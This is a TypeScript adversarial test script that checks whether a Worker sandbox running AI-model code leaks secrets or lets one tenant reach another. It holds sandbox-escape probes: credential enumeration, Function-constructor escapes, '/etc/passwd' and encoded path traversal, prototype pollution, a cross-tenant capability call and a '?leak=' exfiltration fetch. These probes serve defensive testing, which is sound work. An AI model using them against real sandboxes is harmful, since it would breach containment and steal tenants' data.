/**
 * feat-020 — the isolation claim, attacked harder than feat-015 attacked it.
 *
 * feat-015's `scripts/isolation-probe.ts` enumerated the obvious escapes and
 * showed each one refused. This file is the adversary that does not stop at the
 * obvious, and it exists because a suite that only ever reports "secure" is
 * indistinguishable from a suite that does not work. So two things are true of
 * every probe here:
 *
 * 1. **It dumps what it actually found**, rather than asserting a thing is
 *    empty. `Object.keys(ctx.fs)` is printed, not summarised as "[]". Every
 *    error's full `message` and `stack` is printed, because error text and
 *    stack traces are a classic leak and the cheapest one to forget.
 * 2. **Every byte of every dump is swept** for the deployed shared secret, the
 *    z.ai key when `.dev.vars` holds one, a marker planted in a second tenant's
 *    filesystem, and the DO-internal strings a leak would carry — the tenant
 *    id, an R2 key prefix, a `#private` field name. A find is a FAIL and the
 *    script exits non-zero, so it is a check and not a report.
 *
 * ## What it adds over feat-015
 *
 * - **Error and stack-trace exfiltration.** Every capability is driven into
 *   every failure mode it has, and the full error and stack are swept. A
 *   refusal message that named the tenant, or a stack that carried a host file
 *   path, would be a leak that every "the read returned null" test misses.
 * - **Cross-isolate persistence.** A fresh V8 isolate per call is a load-bearing
 *   claim (`LOADER.get(null, …)`). This mutates `globalThis`, `Object.prototype`
 *   and a module singleton in one call and reads them back in the next; anything
 *   that survives would be a channel between one tenant's run and the next.
 * - **The Durable Object's own storage.** `ctx.storage`, the SQLite the
 *   transcript and the files table live in, reached through the stubs, through
 *   `env.host`, and through `import("cloudflare:workers")`.
 *
 * ## Why this is meaningful locally
 *
 * feat-015 ran deployed and said local `wrangler dev` is not evidence. That
 * finding was about SSE buffering, not about isolation: `wrangler dev` runs the
 * real `workerd`, so the Worker Loader, the fresh isolate and the RPC copy
 * boundary are all exercised locally — an `env.host.env` here throws the real
 * *"The RPC receiver does not implement the method"*, not a stub's. The final
 * evidence is taken deployed to match feat-015; the leak-detection control pair
 * is taken locally, because it needs a deliberately-broken build and that must
 * never be a public deploy.
 *
 *   bun scripts/adversarial-probe.ts <https://host|http://127.0.0.1:8787> [thread]
 */

import { readSharedSecret } from "./lib/ws";

const origin = process.argv[2];
const stamp = Date.now();
const thread = process.argv[3] ?? `feat020-${stamp}`;
/** A second thread is a second Durable Object, which is a second tenant. */
const victimThread = `${thread}-victim`;

if (!origin) {
  console.error("usage: bun scripts/adversarial-probe.ts <https://host> [thread]");
  process.exit(2);
}

const secret = await readSharedSecret();
const zaiKey = await readZaiKey();

/** Planted only in the victim tenant's filesystem, and swept for everywhere. */
const VICTIM_MARKER = `victim-secret-${stamp}`;
const VICTIM_PATH = "/vault/secret.txt";

interface RunResult {
  ok: boolean;
  result?: unknown;
  resultType: string;
  logs: { level: string; text: string }[];
  hostLog: { level: string; text: string; seq: number }[];
  error: { name: string; message: string; stack: string | null } | null;
  failedAt: "load" | "run" | null;
  elapsedMs: number;
  callsInThisIsolate: number;
  envKeys: string[];
}

async function post(path: string, body: unknown): Promise<any> {
  const response = await fetch(`${origin}${path}`, {
    method: "POST",
    headers: { "x-agent-secret": secret, "content-type": "application/json" },
    body: JSON.stringify(body),
  });
  const text = await response.text();
  try {
    return JSON.parse(text);
  } catch {
    return { httpStatus: response.status, body: text.slice(0, 500) };
  }
}

async function get(path: string): Promise<any> {
  const response = await fetch(`${origin}${path}`, {
    headers: { "x-agent-secret": secret },
  });
  const text = await response.text();
  try {
    return JSON.parse(text);
  } catch {
    return { httpStatus: response.status, body: text.slice(0, 500) };
  }
}

function run(onThread: string, code: string, input?: string): Promise<RunResult> {
  return post(`/thread/${onThread}/run`, { code, input }).then((body) => body.run ?? body);
}

/**
 * Injected into every probe. `probe()` records how each attempt ended — a
 * value, a throw, and the `typeof` — because over RPC "did it come back
 * undefined" and "did it throw" are different answers and both are the point.
 * A thrown error's `.stack` is captured too: it is a channel in its own right.
 */
const PROBE_HELPER = `
const show = (v) => {
  if (v === undefined) return "<undefined>";
  if (v === null) return "<null>";
  if (typeof v === "string") return v;
  if (typeof v === "function") return "<function " + (v.name || "anon") + ">";
  try { return JSON.stringify(v); } catch (e) { return "<unserializable " + typeof v + ">"; }
};
const probe = async (label, fn) => {
  try {
    const value = await fn();
    return { label, outcome: "value", type: typeof value, shown: show(value) };
  } catch (err) {
    return {
      label,
      outcome: "threw",
      type: null,
      shown: String(err && err.message || err),
      stack: (err && typeof err.stack === "string") ? err.stack : null,
    };
  }
};
`;

interface Check {
  name: string;
  attack: string;
  code: string;
  input?: string;
  onThread?: string;
  /** Returns null when the attack failed (good), or why it succeeded (bad). */
  succeeded: (result: RunResult) => string | null;
}

const failures: string[] = [];
const transcript: string[] = [];

function envIsExactlyHost(result: RunResult): string | null {
  const keys = result.envKeys.join(",");
  return keys === "host"
    ? null
    : `the isolate's env keys were [${result.envKeys.join(", ")}], not exactly [host]`;
}

console.log(`worker  ${origin}`);
console.log(`thread  ${thread}`);
console.log(`victim  ${victimThread}   (a separate Durable Object = a separate tenant)`);
console.log(`zai key in .dev.vars: ${zaiKey === null ? "no — that check is skipped" : "yes"}`);
console.log("");

// ---------------------------------------------------------------------------
// Setup: the victim writes a secret into its own filesystem, through its own
// sandbox. Nothing below is interesting unless there is something real to reach.
// ---------------------------------------------------------------------------

const planted = await run(
  victimThread,
  `export default async (marker, ctx) => {
     await ctx.fs.write(${JSON.stringify(VICTIM_PATH)}, marker);
     // A second file, large enough to spill to R2, so the victim has a real R2
     // key — a value the attacker's output must never carry.
     await ctx.fs.write("/vault/big.txt", marker + "\\n" + "x".repeat(1024 * 1024));
     return await ctx.fs.read(${JSON.stringify(VICTIM_PATH)});
   };`,
  VICTIM_MARKER,
);
console.log("── setup: the victim tenant writes a secret through its own ctx.fs");
console.log(`   ${JSON.stringify(planted).slice(0, 300)}`);
if (planted.result !== VICTIM_MARKER) {
  console.error(
    "\nFATAL: the victim thread could not write and read its own file, so every " +
      "cross-tenant attack below would fail for the wrong reason.",
  );
  process.exit(1);
}
// The victim's real R2 key, read through a trusted route — swept for below.
const victimFiles = await get(`/thread/${victimThread}/files`);
const victimR2Key: string | null =
  (victimFiles.files ?? []).find((f: any) => f.path === "/vault/big.txt")?.r2Key ?? null;
console.log(`   victim R2 key: ${victimR2Key ?? "<none — the spilled write did not reach R2>"}`);
console.log("");

const checks: Check[] = [
  {
    name: "the capability path works at all (positive control)",
    attack:
      "not an attack. Without it, every refusal below is satisfied by a ctx that " +
      "does nothing, and the whole file proves nothing.",
    code: `export default async (input, ctx) => {
      await ctx.fs.write("/control.txt", "written from inside the isolate");
      const back = await ctx.fs.read("/control.txt");
      const seq = await ctx.log.info("hello from the sandbox");
      return { back, seq, listed: await ctx.fs.list("/") };
    };`,
    succeeded(result) {
      const value = result.result as any;
      if (!result.ok) return `the control failed: ${result.error?.message}`;
      if (value?.back !== "written from inside the isolate") return "ctx.fs did not round-trip";
      if (typeof value?.seq !== "number") return "ctx.log returned no host seq";
      return envIsExactlyHost(result);
    },
  },

  {
    name: "dump every binding and global, and read what is actually there",
    attack:
      "not a spot check. Enumerate globalThis in full and print the count, then " +
      "ask by name for every credential a reader of the source might guess.",
    code: `${PROBE_HELPER}
    export default async (input, ctx) => {
      const globals = Object.getOwnPropertyNames(globalThis);
      return {
        globalCount: globals.length,
        allGlobals: globals,
        suspicious: globals.filter((n) => /key|secret|token|env|zai|agent|api|cred|pass|auth/i.test(n)),
        checks: await Promise.all([
          probe("globalThis.ZAI_API_KEY", () => globalThis.ZAI_API_KEY),
          probe("globalThis.AGENT_SHARED_SECRET", () => globalThis.AGENT_SHARED_SECRET),
          probe("globalThis.env", () => globalThis.env),
          probe("globalThis.LEAK_CANARY", () => globalThis.LEAK_CANARY),
          probe("typeof process", () => typeof process),
          probe("process.env", () => process.env),
          probe("globalThis.Cloudflare", () => globalThis.Cloudflare),
          probe("import node:fs", () => import("node:fs")),
          probe("import node:process then .env", async () => (await import("node:process")).env),
        ]),
      };
    };`,
    succeeded(result) {
      const value = result.result as any;
      if (!result.ok) return `the probe itself failed: ${result.error?.message}`;
      const found = (value?.suspicious ?? []) as string[];
      if (found.length > 0) return `credential-shaped globals present: ${found.join(", ")}`;
      return envIsExactlyHost(result);
    },
  },

  {
    name: "the isolate env, and reaching through the loopback binding",
    attack:
      "env is kept from the model, so the question is whether keeping it means " +
      "anything. import('cloudflare:workers').env is the isolate's env; env.host " +
      "is the loopback WorkerEntrypoint — ask it for its env and ctx directly.",
    code: `${PROBE_HELPER}
    export default async (input, ctx) => {
      const mod = await import("cloudflare:workers");
      return {
        envKeys: Object.keys(mod.env ?? {}),
        checks: await Promise.all([
          probe("env.ZAI_API_KEY", () => mod.env.ZAI_API_KEY),
          probe("env.AGENT_THREAD", () => mod.env.AGENT_THREAD),
          probe("env.R2", () => mod.env.R2),
          probe("env.LOADER", () => mod.env.LOADER),
          probe("env.AGENT_SHARED_SECRET", () => mod.env.AGENT_SHARED_SECRET),
          probe("env.host.env", () => mod.env.host.env),
          probe("env.host.ctx", () => mod.env.host.ctx),
          probe("env.host.env.ZAI_API_KEY", () => mod.env.host.env.ZAI_API_KEY),
          probe("env.host.ctx.props", () => mod.env.host.ctx.props),
          probe("env.host.fetch(z.ai)", () => mod.env.host.fetch("https://api.z.ai/")),
        ]),
      };
    };`,
    succeeded(result) {
      const value = result.result as any;
      if (!result.ok) return `the probe itself failed: ${result.error?.message}`;
      for (const check of (value?.checks ?? []) as any[]) {
        if (check.outcome !== "value") continue;
        const shown = String(check.shown);
        if (shown !== "<undefined>" && shown !== "<null>" && !shown.startsWith("<function")) {
          return `${check.label} produced data: ${shown.slice(0, 200)}`;
        }
      }
      return envIsExactlyHost(result);
    },
  },

  {
    name: "read a credential out of the capability stubs' own properties",
    attack:
      "ctx.fs is a stub for a SandboxFs that holds a FileStore, an R2 bucket and " +
      "the tenant id. Ask the stub for each, by every name the source suggests.",
    code: `${PROBE_HELPER}
    export default async (input, ctx) => ({
      fsOwnProps: Object.getOwnPropertyNames(ctx.fs),
      fsKeys: Object.keys(ctx.fs),
      httpKeys: Object.keys(ctx.http),
      logKeys: Object.keys(ctx.log),
      checks: await Promise.all([
        probe("ctx.fs.store", () => ctx.fs.store),
        probe("ctx.fs.tenantId", () => ctx.fs.tenantId),
        probe("ctx.fs.bucket", () => ctx.fs.bucket),
        probe("ctx.fs.env", () => ctx.fs.env),
        probe("ctx.fs['#store']", () => ctx.fs["#store"]),
        probe("ctx.fs.budget", () => ctx.fs.budget),
        probe("ctx.http.allowlist", () => ctx.http.allowlist),
        probe("ctx.http.HTTP_ALLOWLIST", () => ctx.http.HTTP_ALLOWLIST),
        probe("ctx.log.append", () => ctx.log.append),
        probe("ctx.fs.ZAI_API_KEY", () => ctx.fs.ZAI_API_KEY),
      ]),
    });`,
    succeeded(result) {
      if (!result.ok) return `the probe itself failed: ${result.error?.message}`;
      const value = result.result as any;
      for (const check of (value?.checks ?? []) as any[]) {
        if (check.outcome !== "value") continue;
        const shown = String(check.shown);
        if (shown !== "<undefined>" && shown !== "<null>") {
          if (!shown.startsWith("<function") && !shown.startsWith("<unserializable")) {
            return `${check.label} produced data: ${shown.slice(0, 200)}`;
          }
        }
      }
      return null;
    },
  },

  {
    name: "walk the prototype chain and the constructor for a way up",
    attack:
      "the escape a reviewer looks for first: climb from the object you were " +
      "handed to one you were not, and try to reach a Function constructor.",
    code: `${PROBE_HELPER}
    export default async (input, ctx) => ({
      checks: await Promise.all([
        probe("getPrototypeOf(ctx.fs)", () => Object.getPrototypeOf(ctx.fs)),
        probe("ctx.fs.constructor.name", () => ctx.fs.constructor && ctx.fs.constructor.name),
        probe("ctx.fs.constructor.constructor('return globalThis')()",
          () => ctx.fs.constructor.constructor("return globalThis")()),
        probe("Reflect.ownKeys(getPrototypeOf(ctx.fs))",
          () => Reflect.ownKeys(Object.getPrototypeOf(ctx.fs))),
        probe("getOwnPropertyDescriptor(ctx.fs,'read')",
          () => Object.getOwnPropertyDescriptor(ctx.fs, "read")),
        probe("(function(){}).constructor('return this.process')()",
          () => (function () {}).constructor("return this.process")()),
      ]),
    });`,
    succeeded(result) {
      if (!result.ok) return `the probe itself failed: ${result.error?.message}`;
      const value = result.result as any;
      for (const check of (value?.checks ?? []) as any[]) {
        if (check.label.includes("return globalThis") || check.label.includes("return this.process")) {
          // These MUST throw. A value means code generation from strings is on,
          // which is a way out on its own.
          if (check.outcome === "value" && check.shown !== "<undefined>") {
            return `${check.label} returned a value — the Function constructor is reachable`;
          }
        }
      }
      return null;
    },
  },

  {
    name: "drive every capability into every error, and read the message and stack",
    attack:
      "error text and stack traces are the leak everyone forgets. Make ctx.fs, " +
      "ctx.http and ctx.log each throw, and dump the full message AND stack of " +
      "each — a refusal that named the tenant, or a stack carrying a host path, " +
      "is a leak that every 'it returned null' test walks straight past.",
    code: `${PROBE_HELPER}
    export default async (input, ctx) => ({
      checks: await Promise.all([
        probe("fs.read(escaping path)", () => ctx.fs.read("/../../../../etc/passwd")),
        probe("fs.read(non-string)", () => ctx.fs.read({ toString(){ throw new Error("x"); } })),
        probe("fs.write(over the byte budget)", () => ctx.fs.write("/big.txt", "x".repeat(3 * 1024 * 1024))),
        probe("fs.read(missing)", () => ctx.fs.read("/does/not/exist")),
        probe("http.fetch(blocked host)", () => ctx.http.fetch("https://api.z.ai/secret")),
        probe("http.fetch(not a url)", () => ctx.http.fetch("::::")),
        probe("http.fetch(credentials in url)", () => ctx.http.fetch("https://user:pass@example.com/")),
        probe("log.info(a giant line)", () => ctx.log.info("x".repeat(5 * 1024 * 1024))),
        probe("call a method that does not exist", () => ctx.fs.readAllTenants()),
        probe("bare fetch()", () => fetch("https://api.z.ai/")),
      ]),
    });`,
    succeeded(result) {
      if (!result.ok) return `the probe itself failed: ${result.error?.message}`;
      // The per-check sweep below (over the whole transcript) is what catches a
      // secret or an internal in any of these messages or stacks. Here, only
      // assert that none of them handed back a *value* it should have refused.
      const value = result.result as any;
      const back = (value?.checks ?? []).find((c: any) => c.label === "http.fetch(blocked host)");
      if (back && back.outcome === "value") return "ctx.http reached a blocked host";
      const bare = (value?.checks ?? []).find((c: any) => c.label === "bare fetch()");
      if (bare && bare.outcome === "value") return "bare fetch() reached the internet";
      return null;
    },
  },

  {
    name: "mutate globals and prototypes that would outlive the isolate (set)",
    attack:
      "a fresh isolate per call is a claim. Plant a value on globalThis, on " +
      "Object.prototype and on a module singleton; the next probe reads them " +
      "back. Anything that survives is a channel from this tenant's run to the " +
      "next one's.",
    code: `export default async (input, ctx) => {
      globalThis.__LEFT_BEHIND = ${JSON.stringify(VICTIM_MARKER)};
      Object.prototype.__pollution = "polluted";
      globalThis.__calls = (globalThis.__calls ?? 0) + 1000;
      return { set: true, calls: globalThis.__calls };
    };`,
    succeeded(result) {
      if (!result.ok) return `the mutation probe failed: ${result.error?.message}`;
      return null; // The read-back check below is the one that can fail.
    },
  },

  {
    name: "read those mutations back in a fresh isolate (get)",
    attack:
      "the other half. If the isolate is fresh, none of what the previous probe " +
      "planted is here, and callsInThisIsolate has reset to 1.",
    code: `${PROBE_HELPER}
    export default async (input, ctx) => ({
      leftBehind: (typeof globalThis.__LEFT_BEHIND === "undefined") ? "<gone>" : globalThis.__LEFT_BEHIND,
      pollution: (typeof ({}).__pollution === "undefined") ? "<gone>" : ({}).__pollution,
      callsBumped: globalThis.__calls,
    });`,
    succeeded(result) {
      const value = result.result as any;
      if (!result.ok) return `the read-back probe failed: ${result.error?.message}`;
      if (value?.leftBehind !== "<gone>") {
        return `a global survived into a fresh isolate: ${value.leftBehind}`;
      }
      if (value?.pollution !== "<gone>") {
        return `Object.prototype pollution survived into a fresh isolate: ${value.pollution}`;
      }
      if (result.callsInThisIsolate !== 1) {
        return `callsInThisIsolate is ${result.callsInThisIsolate}, not 1 — the isolate is reused`;
      }
      return null;
    },
  },

  {
    name: "supply another tenant's id as an argument to capabilities()",
    attack:
      "the invariant is that the tenant id is bound at DO construction and is " +
      "never a parameter the model can supply. capabilities() takes none — so " +
      "pass one anyway: env.host.capabilities(victim). If the argument is " +
      "honoured, the victim's own ctx.fs comes back and its file reads.",
    code: `${PROBE_HELPER}
    export default async (input, ctx) => {
      const mod = await import("cloudflare:workers");
      const victim = ${JSON.stringify(victimThread)};
      return {
        checks: await Promise.all([
          probe("capabilities(victim) then read the victim's file", async () => {
            const cap = await mod.env.host.capabilities(victim);
            return await cap.fs.read(${JSON.stringify(VICTIM_PATH)});
          }),
          probe("capabilities(victim) then list the victim's root", async () => {
            const cap = await mod.env.host.capabilities(victim);
            return await cap.fs.list("/");
          }),
        ]),
      };
    };`,
    succeeded(result) {
      if (!result.ok) return `the probe itself failed: ${result.error?.message}`;
      const value = result.result as any;
      for (const check of (value?.checks ?? []) as any[]) {
        if (check.outcome === "value" && String(check.shown).includes(VICTIM_MARKER)) {
          return `capabilities() honoured a caller-supplied tenant: ${check.label}`;
        }
      }
      return null;
    },
  },

  {
    name: "reach the Durable Object's own storage",
    attack:
      "the transcript and the files table live in the DO's SQLite. Try to reach " +
      "ctx.storage, a DurableObject stub, and the SQL API from inside the isolate.",
    code: `${PROBE_HELPER}
    export default async (input, ctx) => {
      const mod = await import("cloudflare:workers");
      return {
        checks: await Promise.all([
          probe("globalThis.__STORAGE", () => globalThis.__STORAGE),
          probe("ctx.fs.storage", () => ctx.fs.storage),
          probe("ctx.fs.sql", () => ctx.fs.sql),
          probe("env.host.ctx.storage", () => mod.env.host.ctx.storage),
          probe("env.host.capabilities().then(c => c.fs.storage)",
            async () => (await mod.env.host.capabilities()).fs.storage),
          probe("env.AGENT_THREAD.get", () => mod.env.AGENT_THREAD && mod.env.AGENT_THREAD.get),
        ]),
      };
    };`,
    succeeded(result) {
      if (!result.ok) return `the storage probe failed: ${result.error?.message}`;
      const value = result.result as any;
      for (const check of (value?.checks ?? []) as any[]) {
        if (check.outcome !== "value") continue;
        const shown = String(check.shown);
        if (shown !== "<undefined>" && shown !== "<null>" && !shown.startsWith("<function")) {
          return `${check.label} produced data: ${shown.slice(0, 200)}`;
        }
      }
      return null;
    },
  },

  {
    name: "name another tenant's path, in every spelling the sandbox can build",
    attack:
      "traversal, absolute, doubled slashes, dot segments, percent-encoding, " +
      "backslashes, the victim's own thread id, and the tenant/<id>/<hash> R2-key " +
      "shape — all aimed at a file that really exists in the other Durable Object.",
    code: `${PROBE_HELPER}
    export default async (input, ctx) => {
      const victim = ${JSON.stringify(victimThread)};
      const targets = [
        ${JSON.stringify(VICTIM_PATH)},
        "/../../vault/secret.txt",
        "/../../../../vault/secret.txt",
        "/a/b/../../../vault/secret.txt",
        "/" + victim + "/vault/secret.txt",
        "//" + victim + "/vault/secret.txt",
        "/tenant/" + victim + "/vault/secret.txt",
        "/./vault/secret.txt",
        "/%2e%2e%2f" + victim + "/vault/secret.txt",
        "\\\\..\\\\../vault/secret.txt",
        ${JSON.stringify(VICTIM_PATH)} + " ",
        "/vault/../vault/secret.txt",
      ];
      const results = [];
      for (const path of targets) {
        results.push(await probe(path, () => ctx.fs.read(path)));
      }
      return { results };
    };`,
    succeeded(result) {
      const value = result.result as any;
      if (!result.ok) return `the traversal probe failed: ${result.error?.message}`;
      for (const attempt of (value?.results ?? []) as any[]) {
        if (attempt.outcome === "value" && String(attempt.shown).includes(VICTIM_MARKER)) {
          return `read the victim's file via ${JSON.stringify(attempt.label)}`;
        }
      }
      return null;
    },
  },

  {
    name: "the victim's own thread still has its file (control for the above)",
    attack:
      "not an attack. Rules out the reads above having failed because the " +
      "victim's file was never there.",
    onThread: victimThread,
    code: `export default async (input, ctx) => await ctx.fs.read(${JSON.stringify(VICTIM_PATH)});`,
    succeeded(result) {
      if (result.result !== VICTIM_MARKER) {
        return `the victim's file no longer reads ${VICTIM_MARKER}: ${JSON.stringify(result.result)}`;
      }
      return null;
    },
  },

  {
    name: "smuggle a value out through the one allowed origin",
    attack:
      "ctx.http can reach example.com. If a run could put something it read into " +
      "the URL or the fetched response, that is an exfil channel. It cannot carry " +
      "a credential it never obtained, but the channel itself is worth naming.",
    code: `${PROBE_HELPER}
    export default async (input, ctx) => {
      const r = await ctx.http.fetch("https://example.com/?leak=" + encodeURIComponent(input ?? ""));
      return { status: r.status, sentInUrl: input, bodyBytes: r.bytes };
    };`,
    input: "nothing-reachable-to-send",
    succeeded(result) {
      if (!result.ok) return `the http probe failed: ${result.error?.message}`;
      // Not a failure by itself — the point is that the run had nothing to send.
      // The sweep over the transcript is what would catch a real secret riding
      // out. Recorded, not scored.
      return null;
    },
  },
];

for (const check of checks) {
  const result = await run(check.onThread ?? thread, check.code, check.input);
  const problem = check.succeeded(result);
  const verdict = problem === null ? "PASS" : "FAIL";
  if (problem !== null) failures.push(`${check.name}: ${problem}`);

  const line = JSON.stringify(result);
  // The sweep is over what the ATTACKER's isolate produced. A check that runs
  // on the victim thread (the control that reads the victim's own file) is the
  // victim legitimately reading itself, and folding its output into the sweep
  // would flag the marker the attacker never touched. It is still printed and
  // its verdict still counts; it just is not attacker output.
  if ((check.onThread ?? thread) === thread) transcript.push(line);

  console.log(`── ${verdict}  ${check.name}`);
  console.log(`   attack: ${check.attack}`);
  console.log(
    `   envKeys: ${JSON.stringify(result.envKeys)}  calls: ${result.callsInThisIsolate}  ${result.elapsedMs}ms`,
  );
  console.log(`   ${line.slice(0, 2400)}`);
  if (problem !== null) console.log(`   >>> ATTACK SUCCEEDED: ${problem}`);
  console.log("");
}

// ---------------------------------------------------------------------------
// Where the isolate's writes actually landed, read back through a route the
// sandbox cannot influence.
// ---------------------------------------------------------------------------

const files = await get(`/thread/${thread}/files`);
console.log("── the attacker thread's own file table, read through GET /files");
console.log(`   ${JSON.stringify(files).slice(0, 600)}`);
for (const file of (files.files ?? []) as any[]) {
  if (String(file.path).includes(victimThread) || String(file.r2Key ?? "").includes(victimThread)) {
    failures.push(`a file in the attacker thread references the victim: ${JSON.stringify(file)}`);
  }
}
console.log("");

// ---------------------------------------------------------------------------
// The sweep. Not "did a check look like a leak" but "does any secret or any
// internal appear anywhere in anything the sandbox produced".
// ---------------------------------------------------------------------------

const everything = transcript.join("\n");

// Every needle here is a value the PROBE ITSELF never emits — no label, no
// input, no attack string contains it — so a hit is the sandbox having produced
// it, not the script finding its own tail. That is the discipline feat-015 kept
// by sweeping only the two credentials, and the reason the victim marker is no
// longer fed to any probe as input: it can now only appear on a real leak.
const needles: { label: string; value: string }[] = [
  { label: "AGENT_SHARED_SECRET (provably the deployed value)", value: secret },
  { label: `the victim tenant's file content (${VICTIM_MARKER})`, value: VICTIM_MARKER },
];
if (victimR2Key) {
  needles.push({ label: "the victim tenant's R2 key", value: victimR2Key });
}
if (zaiKey !== null) {
  needles.push({ label: "ZAI_API_KEY (local .dev.vars value)", value: zaiKey });
}
// A host filesystem path in a stack trace is a classic leak. `process.cwd()` is
// the repo root on this machine and appears nowhere in the probe, so a stack
// that carried it would be exposing the host it runs on.
const hostPath = process.cwd();
needles.push({ label: `a host filesystem path (${hostPath})`, value: hostPath });
// The leak-detection control's sentinel. Set LEAK_SENTINEL to a fake,
// real-looking secret in the same process that runs a deliberately-broken build,
// and the sweep names it — without a real credential ever being printed. Off in
// every ordinary run, so it costs a clean run nothing.
const sentinel = process.env.LEAK_SENTINEL;
if (sentinel) needles.push({ label: "the injected LEAK_SENTINEL", value: sentinel });

console.log(`── sweep over every byte of every probe's output (${everything.length} bytes)`);
console.log("   each needle is a value the probe never emits, so a hit is a real leak");
for (const needle of needles) {
  const hit = everything.includes(needle.value);
  console.log(`   ${hit ? "FOUND" : "absent"}  ${needle.label}`);
  if (hit) failures.push(`${needle.label} APPEARED IN SANDBOX OUTPUT`);
}
if (zaiKey === null) {
  console.log("   skipped ZAI_API_KEY — no .dev.vars value on this machine");
}
console.log(
  "\n   note: the shared-secret sweep is the strong one — this script's own requests\n" +
    "   authenticate with that exact string, so its absence is absence of the live value.\n" +
    "   The victim-content and victim-R2-key sweeps are the cross-tenant needles: the\n" +
    "   attacker never legitimately holds either, so either one appearing is a breach.",
);
console.log("");

if (failures.length === 0) {
  console.log(`ALL ${checks.length} CHECKS PASSED — every attack failed, and the sweep is clean.`);
  process.exit(0);
}
console.log(`${failures.length} ATTACK(S) OR SWEEP HIT(S):`);
for (const failure of failures) console.log(`  - ${failure}`);
process.exit(1);

/** The z.ai key from `.dev.vars`, or null. Never from argv. */
async function readZaiKey(): Promise<string | null> {
  if (process.env.ZAI_API_KEY) return process.env.ZAI_API_KEY;
  try {
    const text = await Bun.file(".dev.vars").text();
    for (const raw of text.split("\n")) {
      const line = raw.trim();
      if (!line.startsWith("ZAI_API_KEY=")) continue;
      return line.slice("ZAI_API_KEY=".length).replace(/^"|"$/g, "");
    }
  } catch {
    // No .dev.vars. The sweep says so rather than silently passing.
  }
  return null;
}
